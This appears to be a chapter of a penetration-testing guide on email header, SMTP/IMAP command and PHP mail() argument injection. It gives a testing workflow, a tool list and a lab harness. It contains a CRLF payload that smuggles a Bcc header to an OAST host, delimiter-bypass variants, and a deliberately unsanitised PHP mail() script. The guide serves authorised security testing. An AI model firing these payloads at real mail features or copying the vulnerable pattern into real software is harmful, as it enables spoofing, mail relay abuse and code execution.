# Methodology & Tooling

A repeatable workflow for finding email injection at scale, plus the tools and a
test harness that make each step fast. The oracle here is almost always the
**delivered message** or the **SMTP/IMAP server reply**, not the HTTP response —
set up receiving infrastructure before you start. Legend: `‹…›` · `▸` · `⚑` · `★`.

---

## End-to-end workflow

### 1. Map the mail surface
- Proxy everything through **Burp** (or ZAP/Caido). Exercise every "we'll email
  you / email someone" feature (`02` §1): contact, invite, reset, signup,
  newsletter, share, export-by-email, support tickets.
- For each, record **which fields** exist (`name`, `email`, `subject`, `message`,
  `reply-to`, `cc`, …) and which look least validated (display-name, subject).
- Identify the backend where you can: PHP `mail()` vs an SMTP library vs an email
  API vs a webmail/IMAP front-end (`01` §2) — it decides the exploit class. Error
  messages, `Server`/`X-Powered-By`, `Received:` headers in any mail you do get,
  and JS all help fingerprint.

### 2. Stand up receiving infrastructure (your oracle)
- A **catch-all inbox** or **OAST host** (Burp Collaborator, interactsh) as the
  destination/Reply-To/Bcc target. Use `+tag`/subdomain markers per field.
- Capture the **full raw source** of received mail (all headers + body + MIME).
- For SMTP/IMAP sinks, capture **server reply codes / tagged responses** from app
  errors, debug output, or timing.

### 3. Probe the primitive (one field, one delimiter at a time)
- Inject a **lone-LF** canary that both adds a marker header and self-Bccs:
  `name=John%0aX-Canary-zqxj9:1%0aBcc:‹you›+name@oast.site` (`07` §1).
- If nothing arrives/echoes, climb the delimiter ladder: `%0a` → `%0d%0a` →
  `%0d` → `%250d%250a` → unicode (`../crlf-injection` `05`).
- Learn the filter by sending each metachar (`\n \r : " < space`) separately.

### 4. Classify the sink + pick the variant
- Marker header / extra recipient in the delivered mail → header/recipient
  injection (`04`).
- Injected SMTP/IMAP command executed (reply/data echo) → command injection
  (`05`).
- PHP `mail()` with a user `from`/5th-arg, or a pre-2017 PHPMailer/SwiftMailer/
  zend-mail → test **argument injection → RCE** (`05`, lab-only).

### 5. Weaponize + escalate
- Build the real artifact (silent Bcc / spoofed From / body / MIME / command /
  file-write) and state the **highest demonstrated** rung (`06`).

### 6. Document
- Minimal request + **delivered raw message** / server reply / written file,
  delimiter form + bypass, impact, remediation (`06` checklist).

---

## Tools

### Proxies / manual
- **Burp Suite** — Repeater for hand-crafted field payloads, Intruder for the
  delimiter/keyword ladder, Collaborator for OAST (receive injected mail / DNS),
  match-replace to inject into headers. Paste **raw `\n`/`\r`** in Repeater, not
  `%0a`, when the field is sent as a body value.
- **Caido / ZAP** — equivalents; ZAP has a CRLF/"header injection" active rule.

### Mail / protocol clients
- **swaks** ★ — the Swiss-army SMTP client; script a forged transaction or send a
  test mail through the target MX to your own inbox (`07` §11).
- **openssl s_client -connect ‹mx›:465 / :587 + STARTTLS**, **ncat/`nc`** — drive
  SMTP/IMAP by hand to understand the exact command grammar you're injecting into.
- **`curl`** — POST forms with literal newlines via `--data-urlencode` (`07` §11).
- An **IMAP client** (`openssl s_client -connect ‹host›:993`, or Python
  `imaplib`) to reproduce webmail command grammar.

### Scanners / automation
- **nuclei** — community templates for CRLF/header-injection and specific mailer
  CVEs (PHPMailer CVE-2016-10033 etc.); run the mailer-CVE templates against PHP
  targets.
- **crlfuzz / gf (`gf crlf`) / qsreplace** — fuzz CR/LF across parameters at
  scale (shared with `../crlf-injection` `08`); pipe candidate params through a
  lone-LF Bcc payload and watch your OAST.
- **command-injection-tester** (Email-Analysis-Toolkit) — checks SMTP/POP3/IMAP
  servers for command injection.
- Composer/`retire`/SCA — flag bundled PHPMailer/SwiftMailer/zend-mail versions in
  the 2016-CVE range.

### Payload sources
- OWASP WSTG-INPV-10; HackTricks "SMTP/IMAP injection" & "Email Injections";
  PayloadsAllTheThings `CRLF Injection` + mail notes; SecLists.

---

## A minimal SMTP/IMAP test harness (lab)

Spin up a local target + a capture server so you can validate payloads without
touching anyone else's mail. **Run only against your own lab.**

**Capture inbox (debugging SMTP sink that prints, never delivers):**
```bash
# Python's debugging server prints every message it receives, delivers nothing:
python3 -m aiosmtpd -n -l 127.0.0.1:1025      # or: python3 -m smtpd -c DebuggingServer -n 127.0.0.1:1025
```
Point the vulnerable app's SMTP host at `127.0.0.1:1025` and read the injected
headers/recipients it prints.

**Reproduce a PHP `mail()` header-injection lab:**
```php
<?php // lab-vuln.php — AUTHORIZED LAB ONLY
$to="dest@lab.test";
$headers="From: ".$_GET['email']."\r\n";     // user input → header, no sanitization
mail($to,"Subject",$_GET['msg'],$headers);
// configure sendmail_path to a catch script that dumps argv+stdin to a file.
```
Catch-sendmail stub to inspect argv (proves 5th-arg injection safely):
```bash
#!/bin/sh
# /usr/local/bin/catch-sendmail  — logs args+body instead of sending
echo "ARGS: $*" >> /tmp/maillog ; cat >> /tmp/maillog ; echo "----" >> /tmp/maillog
```
Set `sendmail_path = /usr/local/bin/catch-sendmail -t -i` in `php.ini`; fire the
`-X`/`-O` payloads from `07` §9 and confirm the flags land in `/tmp/maillog`
**without** actually writing to a webroot.

**Drive an IMAP injection by hand:**
```bash
openssl s_client -quiet -connect ‹lab-imap›:993
a1 LOGIN user pass
a2 SELECT "INBOX"
# then replay the webmail request with the mailbox payload from 07 §8 and diff the replies
```

---

## Scaling across a wide scope (bug bounty)

```
enumerate every mail-sending feature + webmail
   → catalog fields per feature (name/email/subject/reply-to/…)
   → fire a lone-LF self-Bcc + marker-header canary into each (unique +tag per field)
   → watch the catch-all inbox / OAST for which fields deliver forged headers
   → for hits: classify sink, climb to spoof/body/MIME/command (04/05)
   → PHP targets: test mail() 5th-arg + bundled mailer CVEs (05, lab-only)
```

> ⚑ A scanner "CRLF" hit or an echoed byte is **not** a delivered forged header.
> Confirm with the actual received message (or server reply / written file) before
> reporting, keep every injected recipient on your own addresses, delete anything
> you write, and respect rate limits and out-of-scope lists.
